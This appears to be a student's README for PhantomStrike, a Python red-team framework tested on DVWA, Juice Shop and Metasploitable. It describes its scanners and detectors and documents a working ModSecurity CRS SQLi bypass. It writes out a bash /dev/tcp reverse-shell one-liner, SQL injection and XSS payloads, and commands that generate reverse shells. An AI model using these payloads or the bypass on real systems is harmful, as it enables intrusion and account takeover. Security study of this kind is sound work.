# PhantomStrike

A modular, automated red team framework built from scratch in Python — using raw sockets and raw HTTP instead of wrapping existing tools like Nmap or SQLMap. Built to understand offensive security tooling at the protocol level, not just to use it.

> ⚠️ **Authorized testing only.** This tool is built and tested exclusively against systems I own or have explicit permission to test: DVWA, Metasploitable, OWASP Juice Shop, and `scanme.nmap.org`.

## Why raw sockets?

Most student pentest projects wrap Nmap, SQLMap, or Metasploit behind a CLI. PhantomStrike doesn't — the scanner, recon engine, and vulnerability detector are built directly on Python's socket and `requests` libraries. The point isn't to outperform mature tools; it's to demonstrate real understanding of what those tools are doing underneath: TCP handshakes, HTTP request construction, banner parsing, timeout/RST behavior, boolean-based confirmation logic, and so on.

## Pipeline
Recon → Endpoint Discovery → Port Scanner → Vulnerability Detector → Payload Generator → Report Generator

Each phase is a standalone module that can also run independently via the CLI.

## Status
```
| Phase | Module                     | Status                          |
|-------|----------------------------|---------------------------------|
| 0     | Foundation                 | ✅ Done                         |
| 1     | Recon Engine               | ✅ Done                         |
| 2     | Port Scanner               | ✅ Done                         |
| 3     | Vulnerability Detector     | ✅ Done                         |
| 3.5   | Endpoint Discovery         | ✅ Done (see limitations below) |
| 4     | Payload Generator          | ✅ Done                         | 
| 5     | Report Generator           | ✅ Done                         |
| 6     | Integration & polish       | ⬜ Not started                  |
```
## Phase 1 — Recon Engine

- **Subdomain enumeration**: wordlist brute-force + DNS resolution, multi-threaded via `ThreadPoolExecutor`
- **Certificate Transparency lookup**: passive OSINT via crt.sh, merged with wordlist results before resolution. Includes retry logic and graceful degradation — crt.sh is a free public service with known reliability issues (confirmed during development: observed timeouts, 502s, and 404s across consecutive runs), so the tool falls back to wordlist-only results rather than failing the whole recon run.
- **WHOIS lookup**: registrar and domain metadata via `python-whois`
- **Shodan search**: optional, gated behind a `SHODAN_API_KEY` environment variable — the tool works fully without it
- **Google dork generation**: passive-only, generates ready-to-use dork query strings across 6 categories (exposed files, admin panels, directory listings, config/backup leaks, error pages, subdomain discovery). Gated behind an explicit `--dorks` flag so it doesn't run on every recon call.

## Phase 2 — Port Scanner

- **TCP connect scanning** (`connect_ex()`) — full three-way handshake, no root required. Raw SYN (half-open) scanning was deliberately deferred to backlog in favor of shipping a working end-to-end MVP first; same "prove the pipeline, then optimize" pattern used elsewhere in the project.
- **Threaded scanning** via `ThreadPoolExecutor`, with banner grabbing done *inline within each worker thread* rather than deferred to the main thread after `as_completed()` — the latter caused empty banners on slow services (Telnet, SMTP) that perform ident/reverse-DNS lookups before greeting.
- **Two independent timeouts**: a fast `DEFAULT_SOCKET_TIMEOUT` for the connect itself, and a longer `BANNER_GRAB_TIMEOUT` for slow-to-greet services — tuned against real behavior observed on Metasploitable 2.
- **Service detection**: banner pattern-matching first (more reliable than port number alone — services get moved to nonstandard ports constantly in real engagements), falling back to a well-known port map.
- Tested against `scanme.nmap.org` and Metasploitable 2 (12 open ports across FTP, SSH, Telnet, SMTP, DNS, HTTP, RPC, NetBIOS, SMB) with banners and service detection confirmed working across a real mixed-service target.

## Phase 3 — Vulnerability Detector

Rule-based only (no AI) — the AI-assisted false-positive triage layer originally scoped for this phase was deferred and bundled with Phase 5's AI report generator instead, once API billing is set up.

**Core design principle: a finding is only marked `confirmed: true` if it's backed by real, verifiable evidence — not pattern-matching alone.** Every finding includes a `verification_method` field documenting exactly how it was confirmed:

- **SQL Injection** — four independent checks, each looking for a different kind of proof:
  - `boolean_diff` — sends a TRUE/FALSE payload pair, confirms only if the response bodies genuinely diverge (not just "payload appears in response")
  - `time_based` — measures response time against a `SLEEP(5)` payload vs. baseline, catching blind SQLi with no visible output difference
  - `error_signature` — matches known DB error strings in the response (lower-confidence signal; proves the input reached the query unsanitized, not necessarily that it's exploitable)
  - `auth_bypass_status_diff` — comment-truncation payloads (`' or 1=1--`) that delete a downstream check (like a password comparison) entirely, rather than just satisfying a boolean condition. These are *designed* to look like a normal successful response, so `boolean_diff`/`error_signature` can't catch them — confirmed instead via an HTTP status-code flip (401→200) against a known-bad baseline. Added after real testing against OWASP Juice Shop's login endpoint showed the generic boolean-tautology payloads (`1' OR '1'='1`) genuinely don't work there — the injected `OR` clause still leaves the password-hash comparison in place, so only a comment-based payload that truncates the query bypasses it. This is a good example of the payload-coverage-gap lesson repeated throughout this project: a detector's payload list is always narrower than the real attack surface, and testing against a second, differently-shaped target is what surfaces that.
- **Reflected XSS** — confirms only if a payload containing a fresh per-run random token comes back **unescaped and verbatim** in the response. This rules out the classic false-positive trap of "the payload string shows up somewhere" (e.g. inside an error message) counting as a hit.
- **Local File Inclusion** — confirms via actual content-pattern matching against real `/etc/passwd` output (`root:.*:0:0:`), not "response changed" or "status 200" — both of which are unreliable signals on their own.
- **Default credential check** (bonus) — attempts a short list of common credential pairs against a login form using a persistent `requests.Session()`, scraping any CSRF token present on the login page fresh before each attempt. Confirms success via the genuine *absence* of the target's known login-failure string from the response, not status code alone (login pages frequently return 200 on both success and failure).

### Config-driven, multi-endpoint targeting (TargetProfile)

Everything above originally only worked against one manually-specified `--target`/`--param` at a time — tuned specifically to DVWA's shape (query-string GET, `Submit=Submit`, one param per CLI call). A `TargetProfile` (JSON file, see `profiles/dvwa_example.json` / `profiles/juiceshop_example.json`) describes a whole engagement instead: multiple endpoints, each with its own method (GET/POST), body type (query-string or JSON), the params to test, baseline values for every other field so the request stays well-formed, and an `auth` block (login flow, CSRF handling, failure string, or just a static cookie).

```bash
python3 main.py vuln --profile profiles/dvwa_example.json
```

`VulnDetector` loops every param on every endpoint in the profile automatically — no more one `--param` call per field. `noise_patterns` (regexes for session tokens, per-request nonces, etc.) get stripped before `boolean_diff` comparisons, since a page with a per-request token embedded in it would otherwise show a byte-count diff on *every* request pair regardless of whether a payload did anything. `check_default_creds()` pulls field names, CSRF handling, and the failure string from `profile.auth` instead of DVWA's hardcoded field names, so it generalizes to a login form shaped completely differently. The legacy single `--target`/`--param` CLI mode is unchanged and still works exactly as before.

**Validated against two genuinely differently-shaped real targets, not just DVWA**: DVWA (query-string GET, cookie auth, no structured 401/200 semantics) and OWASP Juice Shop (JSON POST body, real REST-style auth-failure status codes). This is what actually surfaced the `auth_bypass_status_diff` gap above — DVWA's shape never exercised it.

### Real engineering problems found and fixed during testing

Several of these came from testing against a real target rather than assuming request behavior would "just work":

- **Form submission requires more than the payload param.** DVWA's SQLi page silently no-ops without a `Submit=Submit` parameter alongside the injected field — confirmed by comparing raw `curl` requests with and without it. Added `extra_params`/`extra_static_params` support so any static form fields (submit buttons, hidden tokens) can be passed alongside the payload.
- **Multi-cookie targets need a raw cookie header, not a single session ID.** DVWA gates content behind *two* cookies (`PHPSESSID` and `security`), so a dict keyed to one cookie name silently fails authentication. Switched `--cookie` to accept a raw `Cookie:` header string copied straight from devtools instead.
- **Generic boolean-tautology SQLi payloads don't cover comment-truncation bypasses.** See `auth_bypass_status_diff` above — found via real Juice Shop testing, not assumed.
- **CSRF-protected POST forms can produce unreliable `boolean_diff` results.** `check_default_creds()` correctly re-scrapes a fresh CSRF token before every login attempt; the generic `detect_sqli`/`detect_xss`/`detect_lfi` path does not — it reuses whatever static token value was baked into the profile. On a single-use-token form, sending a TRUE payload and then a FALSE payload back-to-back can burn the token on the first request and get the second one rejected by the CSRF check itself, producing a genuine, *reproducible* byte-count difference that has nothing to do with SQL injection. **Confirmed during testing**: DVWA's `login.php` reported `confirmed: true` boolean-based SQLi on both `username` and `password` with an identical ~50-byte diff across separate runs — too consistent to be random page noise, and not corroborated by any actual login bypass when checked manually. Treat any `boolean_diff` finding on a CSRF-protected form as needing manual verification before trusting it. A proper fix — re-scraping a fresh token before each request in `_send()` when a profile defines one — is scoped but not yet built (tracked as backlog).

### Security-level evasion testing (DVWA low / medium / high)

Ran all three core detectors against DVWA at each security tier to see what survives basic filtering — real evidence, not assumption, in every case below:

| Detector | Low | Medium | High | Why |
|---|---|---|---|---|
| SQLi | confirmed | blocked | blocked | quote escaping blocks breakout entirely |
| XSS | confirmed | confirmed (bypass) | confirmed | filter blacklists `<script>` tag only |
| LFI | confirmed (traversal+path) | confirmed (path only) | blocked | medium blocks traversal, not bare path; high switches to a whitelist |

**Traversal depth is install-specific and was found empirically, not assumed.** The originally-assumed depth (4 levels of `../`) never worked on this install at *any* security level — not because of filtering, but because this DVWA deployment sits 6 directory levels below filesystem root. Confirmed via a depth-sweep (1–6) cross-checked against Apache's error log, which showed the literal path PHP attempted to `include()` at each depth. `LFI_PAYLOADS` now sweeps depths 4–8 to improve the odds of landing on the right depth on a different install, though a fully dynamic depth-detection pass would be the more robust fix (tracked as a known limitation, not yet built).

**Lesson worth calling out:** none of DVWA's XSS or LFI filters were defeated by a clever encoding trick — they were defeated by the filter's *scope* being narrower than the actual attack surface (blacklisting one tag, or one traversal pattern, while leaving an equally valid alternate route completely uncovered). This matters more for the detector's design than any single bypass: real-world WAFs and input filters fail the same way far more often than they fail to a sophisticated payload.

## Phase 3.5 — Endpoint Discovery

Every profile above (`dvwa_example.json`, `juiceshop_example.json`) was originally written by hand — manually finding each vulnerable endpoint, reading its form/param shape, and encoding it into JSON. `EndpointCrawler` automates that first step:

```bash
python3 main.py discover --target "http://127.0.0.1/dvwa/" --cookie "PHPSESSID=xxx; security=low" --output profiles/dvwa_discovered.json
```

- **BFS crawl** of same-domain pages (depth/page-count capped, rate-limited)
- **Form parsing** via BeautifulSoup, classifying every field automatically: real text/email/password inputs become `test_params`, submit buttons become `extra_static_params`, hidden/CSRF-looking fields and checked checkboxes become `default_params`-only (present on every request, never injected into)
- **Query-string param extraction** from crawled links
- Emits a profile in the exact `TargetProfile` schema `VulnDetector` already consumes — **verified end to end**: a mock site with a query-param SQLi link, a CSRF-protected login form, and an XSS form buried on a nested page was crawled, classified, and fed straight into `vuln --profile` with zero manual JSON edits.
- **Tested against real, authenticated DVWA**: a single `discover` run surfaced **18 testable endpoints** automatically (`sqli`, `sqli_blind`, `xss_r`, `xss_s`, `xss_d`, `csp`, `javascript`, `open_redirect`, `cryptography`, `login.php`, and more) with correct nested paths — a task that previously took several manual profile-writing passes.

### What it does NOT do (real limitations, not hidden ones)

- **No JavaScript execution.** This is a `requests` + BeautifulSoup crawler, not a headless browser. Anything rendered client-side or loaded via AJAX/fetch after page load (SPA content — e.g. parts of Juice Shop's Angular frontend) is invisible to it. Real coverage of that needs Selenium/Playwright, a much heavier dependency — tracked as backlog, not built here, same "flag it, don't fake it" pattern as raw SYN scanning.
- **`auth` beyond a static cookie is still manual.** Discovery carries the `--cookie` used to crawl into the generated profile's `auth.cookie` field, so an authenticated crawl stays authenticated when handed to `vuln` — but it has no way to infer your actual login flow. `login_url`, `field_map`, `csrf_token` regex, and `failure_string` for `check_default_creds()` still need to be written by hand.
- **Session lifetime matters more as scan scope grows.** A 3-endpoint hand-written profile finishes fast enough to never hit a session timeout; an 18-endpoint auto-discovered profile takes meaningfully longer (each SQLi check alone runs 15+ requests per param, including a 5-second time-based payload), so a short-lived session can expire mid-scan even if it was valid when discovery started. Worth verifying a session is genuinely authenticated (a direct `curl` returning `200`, not a `302` redirect to a login page) immediately before a long scan, not just before discovery.
- **Inherits the CSRF-reuse limitation** described in Phase 3 above — a discovered profile bakes in whatever token value was present at crawl time, same as a hand-written one.

### Known bug fixed during testing

`urljoin()` treats the last path segment of a URL without a trailing slash as a filename, not a directory — `urljoin('http://host/dvwa', 'login.php')` silently drops `dvwa` entirely, producing `http://host/login.php`. This corrupted every discovered endpoint's URL when `--target` was passed without a trailing slash. Fixed by normalizing any URL used as a join-base to end in `/` unless its last segment genuinely looks like a file (contains a `.`). Confirmed via a mock site reproducing DVWA's exact path shape before and after the fix.

## Phase 4 -- Payload Generator

- **5 reverse shell languages**: bash, python, powershell, php, perl -- each built from a real reference implementation, not a wrapped library. Every payload takes `--lhost`/`--lport` and returns a ready-to-use string.
- **Base64 encoding, language-aware**: `--encode base64` is not a single blind UTF-8 encode across all languages. PowerShell's `-EncodedCommand` flag expects the underlying string encoded as UTF-16LE *before* base64 -- PowerShell's internal string type is UTF-16LE (a .NET-ism), so feeding it UTF-8-encoded bytes causes every other byte to be misread as part of a 2-byte character, silently garbling the command. `encode_base64()` detects `language == "powershell"` and switches encoding accordingly; every other language uses plain UTF-8, since none of them go through `-EncodedCommand`. Confirmed correct by decoding the actual output and checking for the interleaved null bytes UTF-16LE produces, not just "it ran without an error."
- **`--output` flag**: optionally saves the generated payload to a file instead of printing to stdout. Composes cleanly with `--encode`.

### Real-world validation

Every language was tested against a real listener, not just checked for correct-looking syntax:

```
+------------+-----------------------------------+-------------------------------------------------+
| Language   |            Target                 |                     Result                      |
+------------+-----------------------------------+-------------------------------------------------+
| bash       | localhost                         | confirmed -- live shell caught                  |
| python     | localhost                         | confirmed -- live shell caught                  |
| php        | Metasploitable 2 (host-only net)  | confirmed -- live shell caught                  |
| perl       | Metasploitable 2 (host-only net)  | confirmed -- live shell caught                  |
| powershell | Win 7 VM                          | confirmed -- live shell caught                  |
+------------+-----------------------------------+-------------------------------------------------+
```


php and perl were deliberately tested against Metasploitable rather than localhost, to prove the payloads work across a real network hop and against a genuinely different OS/interpreter build, not just loopback on the dev machine.

### A real portability bug found during testing (not in the tool -- in how reverse shells get invoked)

The bash payload (`bash -i >& /dev/tcp/{lhost}/{lport} 0>&1`) failed with `zsh: no such file or directory: /dev/tcp/...` when pasted directly into a zsh shell -- which matters because **Kali defaults root to zsh**, not bash. `/dev/tcp` net redirection is a bash-specific feature; zsh parses the `>&` redirect itself before `bash -i` ever gets a chance to run, so the payload dies before it even reaches bash.

This isn't a bug in the payload -- the generated string is correct bash syntax. It's a reminder that a generated reverse shell has to be launched *from* a bash process, not just *contain* bash syntax. Fixed for testing by wrapping the payload as `bash -c '...'` (or simply running `bash` first, then pasting the payload inside that subshell). Worth remembering during real engagements too: if a target's default shell isn't bash, a `/dev/tcp`-based payload will silently fail with no obvious clue why, even though `/bin/bash` is present on the system.

## Phase 4.5 — WAF Evasion (WAFEvasionTester)

The WAF Testing section above showed every detector payload getting blocked at anomaly score 18. Phase 4.5 builds a dedicated evasion module (`phantomstrike/vuln/waf_evasion.py`) that takes the existing SQLi payload lists and generates obfuscated variants, then re-tests them against the same ModSecurity + CRS 3.3.9 setup to find what actually changes the outcome.

```bash
python3 main.py evade --target "http://127.0.0.1/dvwa/vulnerabilities/sqli/" --param id \
  --cookie "PHPSESSID=xxx; security=low" --extra-params "Submit=Submit"
```

Results are classified into 4 outcome buckets — not a binary blocked/not-blocked — because a bare HTTP 500 (WAF passed it through, backend errored) is a meaningfully different, weaker signal than a clean 200 (WAF passed it AND backend responded normally):

- `waf_blocked` — HTTP 403, anomaly score crossed threshold 5
- `landed` — non-403, backend responded normally — the real signal
- `backend_error` — WAF passed it through (5xx), backend choked — inconclusive
- `no_response` — request failed at the network layer

### Techniques tested (96 variants total against DVWA + CRS 3.3.9)
```
| Technique                                                  | Source                           | Result                                                     |
|------------------------------------------------------------|----------------------------------|------------------------------------------------------------|
| Comment-splitting (`OR` → `OR/**/`)                        | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| Case randomization (`OR` → `oR`)                           | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| Whitespace — inline comment (`/**/`)                       | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| Whitespace — tab (`\t`)                                    | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| Whitespace — newline (`\n`)                                | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | backend_error (self-inflicted SQL syntax break)            |
| Whitespace — vertical tab (`\x0B`)                         | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403) — CVE-2020-22669 confirmed patched in 3.3.9  |
| MySQL versioned comments (`/*!50000OR*/`)                  | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| HTTP Parameter Pollution (duplicate param, both orderings) | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| Double URL-encoding (`'` → `%2527`)                        | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | Blocked (403)                                              |
| Overlong UTF-8 quote (`'` → `%C0%A7`)                      | SQLI_BOOLEAN_PAIRS + AUTH_BYPASS | **WAF score 0** — detection gap (see below)                |
```
### Finding 1 — Overlong UTF-8 encoding: real detection gap, no working exploit

`overlong_utf8_quote` (replacing `'` with its invalid 2-byte overlong UTF-8 encoding `%C0%A7`) produced 3 non-403 responses when sent as GET query-string parameters against DVWA. Checking the ModSecurity audit log confirmed `SecAuditLogParts` includes the `H` section (matched rules + anomaly score) — its complete absence from these 3 transactions means **anomaly score = 0**, not a near-miss under threshold 5. libinjection and every 942xxx pattern rule were completely blind to this encoding on GET params.

However, manual verification showed no working exploit: response bodies were identical to a normal `id=1` baseline (one row, not all users), confirming PHP/mysqli never decoded `%C0%A7` back into a functional `'`. The injection string never broke out of its quoted SQL context. **Root cause**: PHP's `$_GET` does one URL-decode pass and stops — it never normalizes overlong UTF-8 bytes. WAF-layer gap confirmed; end-to-end chain broken at the backend.

When the same technique was retested against Juice Shop's JSON POST endpoint (raw `\xc0\xa7` bytes embedded in the JSON body rather than URL-encoded), the result changed: libinjection caught the raw bytes as fingerprint `s61c` and scored CRITICAL (5), triggering a 403. The same technique produces anomaly score 0 against URL-decoded GET params and anomaly score 5 against raw bytes in a JSON body — different processing pipelines, different normalization behavior, different outcome.

### Finding 2 — SQLite GLOB operator: confirmed full end-to-end bypass

After exhausting string-obfuscation techniques, the evasion approach shifted to attacking **libinjection's fingerprint coverage** rather than CRS's transformation pipeline. libinjection uses a finite database of known SQLi fingerprints — if a payload generates a fingerprint not in that database, it scores 0 on rule 942100 regardless of how obvious the SQL looks to a human reader.

Testing SQLite-specific operators against Juice Shop's `/rest/user/login` (JSON POST, Node.js + Sequelize + SQLite backend, proxied through Apache + ModSecurity + CRS 3.3.9):

Payload: ' OR email GLOB '*'--


**Result: confirmed full end-to-end bypass.**

- **WAF**: only rule `920350` fired (numeric IP in `Host:` header — fires on every `127.0.0.1` request regardless of payload, contributes WARNING score 3). Zero 942xxx SQLi rules fired. libinjection never recognized `GLOB` as a SQLi-shaped token. **Total anomaly score: 3** (below threshold 5, entirely from an unrelated protocol rule).
- **Backend**: SQLite executed `SELECT ... WHERE email='' OR email GLOB '*'--`, which matched every row. Sequelize returned the first user. Juice Shop issued a real JWT auth token for `admin@juice-sh.op`.

This is a genuine, confirmed finding — not a near-miss, not a WAF-layer-only gap. Both halves of the chain verified independently: the WAF audit log shows no SQLi rule match, and the response body contains a real auth token.

**Why GLOB works where OR 1=1 doesn't**: `GLOB` is a SQLite-specific operator (case-sensitive pattern matching, similar to `LIKE` but using Unix glob syntax). It doesn't appear in libinjection's fingerprint database because it's not valid SQL in MySQL, PostgreSQL, or MSSQL — only SQLite. CRS's pattern-matching rules (942xxx) similarly don't match `GLOB` as a keyword. The payload is invisible to both detection layers simultaneously.

**What this finding means for real engagements**: a WAF bypass is only useful if the backend executes it. This one does. The specific conditions required are: SQLite backend (common in Node.js applications — Sequelize defaults to SQLite in many configurations), a login endpoint with a quoted string injection point, and CRS at paranoia level 1 (the default). All three were present in the Juice Shop setup. Against a MySQL or PostgreSQL backend, `GLOB` would produce a syntax error and the chain would break at the backend — the technique is SQLite-specific, not a universal bypass.

### CVE-documented technique confirmed patched

Vertical tab (`\x0B`) as a whitespace substitute was grounded in CVE-2020-22669 / CRS GitHub issue #1727, which documented a real bypass against CRS 3.2.0 using this exact character. Against CRS 3.3.9, it was blocked cleanly at 403. This is a citable "confirmed patched" result — not just assumed.

### What this evasion phase does and doesn't prove

Testing 96 variants across 7 technique classes against one specific CRS version (3.3.9) at paranoia level 1 proves something real about CRS's coverage for these technique families — not about WAF evasion in general. A commercial WAF (Cloudflare, Akamai, F5) may have entirely different blind spots. The GLOB bypass is real and specific: it works because libinjection's fingerprint database doesn't include SQLite-only operators, not because CRS is generally weak. Targeting a different backend dialect would require a different technique.

## Phase 5 
Added Report generator with dynamic executive summary

## Usage

```bash
# Full recon
python3 main.py recon --target example.com

# Include Google dork generation
python3 main.py recon --target example.com --dorks

# Port scan
python3 main.py scan --target 192.168.1.10 --ports 1-1000

# Auto-discover endpoints and generate a profile
python3 main.py discover --target "http://localhost/dvwa/" --cookie "PHPSESSID=xxx; security=low" --output profiles/dvwa_discovered.json

# Vulnerability scan against every endpoint/param in a profile
python3 main.py vuln --profile profiles/dvwa_discovered.json

# Vulnerability scan against a single param (legacy mode, still fully supported)
python3 main.py vuln --target "http://localhost/dvwa/vulnerabilities/sqli/" --param id \
  --cookie "PHPSESSID=xxx; security=low" --extra-params "Submit=Submit"

# Default credential check -- profile-driven or legacy
python3 main.py vuln --profile profiles/dvwa_example.json --check-creds
python3 main.py vuln --target "http://localhost/dvwa/login.php" --param unused --check-creds

# Payload generation
python3 main.py payload --type reverse_shell --lhost 10.0.0.5 --lport 4444 --lang python

# Payload generation, base64-encoded and saved to a file
python3 main.py payload --type reverse_shell --lhost 10.0.0.5 --lport 4444 --lang powershell --encode base64 --output shell.txt

# Report generation (Phase 5, not yet implemented)
python3 main.py report --target example.com

# Generate a report for any target
python3 main.py report --target http://127.0.0.1/dvwa/vulnerabilities/sqli/

# With a custom output path
python3 main.py report --target http://127.0.0.1/dvwa/ --output custom_report.pdf

# The report generator will automatically load:
# - output/recon_<target>.json (if available)
# - output/scan_<target>.json (if available)
# - output/vuln_<sanitized_target>.json (required)
```

## Setup

```bash
git clone https://github.com/Mehtazcode/PhantomStrike.git
cd PhantomStrike
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
python3 main.py --help
```

Optional environment variables:

```bash
export SHODAN_API_KEY="your_key_here"      # enables shodan_search()
export ANTHROPIC_API_KEY="your_key_here"   # enables AI-assisted reporting (Phase 5, planned)
```

## Architecture

```
PhantomStrike/
├── main.py                     # CLI entry point (argparse)
├── phantomstrike/
│   ├── core/                   # config, banner, TargetProfile
│   ├── recon/                  # Phase 1 - ReconEngine
│   ├── discovery/               # Phase 3.5 - EndpointCrawler
│   ├── scanner/                # Phase 2 - PortScanner
│   ├── vuln/                   # Phase 3 - VulnDetector
│   ├── payload/                # Phase 4 - PayloadGenerator
│   ├── report/                 # Phase 5 - ReportGenerator
│   └── utils/                  # shared logger
├── profiles/                   # TargetProfile JSON files (hand-written or discovered)
├── data/wordlists/
├── output/                     # JSON results and PDF reports (gitignored)
└── learning_exercises/         # raw socket fundamentals exercises
```

## About

Built by Pratham, final-year B.Tech Computer Engineering student, as a portfolio project for penetration testing roles.

This is a work in progress, built at ~1–2 hours/day. Follow along for updates as each phase ships.

## WAF Testing (ModSecurity + OWASP CRS)

DVWA and Metasploitable prove the detector's logic works, but they're intentionally vulnerable training platforms with toy filters — not evidence the tool holds up against anything resembling production defenses. To test that, ModSecurity (Apache module) with the OWASP Core Rule Set (CRS 3.3.9) was installed in front of the same DVWA instance, running in full blocking mode (`SecRuleEngine On`, anomaly-score threshold of 5 — CRS's documented default), and every detector was re-run against DVWA-low.

**Result: every payload sent by every detector was blocked, with independent rule categories firing for each attack type.**

```
+----------+---------------------------------------+------------------------------+
| Detector | CRS rules triggered                   | Result                       |
+----------+---------------------------------------+------------------------------+
| SQLi     | 942100 (libinjection), 942190, 942360 | 403 - anomaly score 18       |
| XSS      | 941100 (libinjection), 941110, 941120,| 403 - blocked every variant, |
|          | 941160                                | including onerror= handler   |
|          |                                       | payload that beat DVWA-high  |
| LFI      | 930100, 930110, 930120, 932160 (RCE)  | 403 - blocked traversal AND  |
|          |                                       | the bare-path payload that   |
|          |                                       | beat DVWA-medium             |
+----------+---------------------------------------+------------------------------+
```

The most notable result: CRS's **event-handler vector rule (`941120`)** caught `<img src=x onerror=alert(...)>` — the exact payload that bypassed DVWA's own XSS filter at *every* security level, including high. This is the clearest evidence that DVWA's built-in filters and a real-world rule set are not equivalent difficulty tiers; CRS's XSS detection covers attack surface (event handlers, not just `<script>` tags) that DVWA's blacklist never accounted for regardless of its "security level" setting.

Similarly, the bare `/etc/passwd` absolute-path LFI payload — which bypassed DVWA-medium's traversal-only filter — was independently caught by CRS's `930120` "OS File Access Attempt" rule, which matches the literal string `etc/passwd` anywhere in the request regardless of path syntax, plus a second, unrelated RCE rule (`932160`) for the same payload. Multiple overlapping rule categories catching the same attack is a real demonstration of defense-in-depth, something none of DVWA's single-purpose filters provide.

**What this test does and doesn't prove.** A signature/anomaly-scoring WAF like CRS is built to catch known attack patterns — it's very effective against exactly the kind of payloads this detector generates, which resemble textbook SQLi/XSS/LFI syntax. It says nothing about the detector's ability to find business-logic flaws, novel encoding tricks that evade CRS's own patterns, or vulnerabilities that don't require an obviously "attack-shaped" payload to trigger. Getting blocked by CRS here is a meaningful result, but it's a test of the payloads' signature-recognizability, not a full measure of the tool's real-world effectiveness — that's what ongoing bug bounty work (tracked separately) is for.
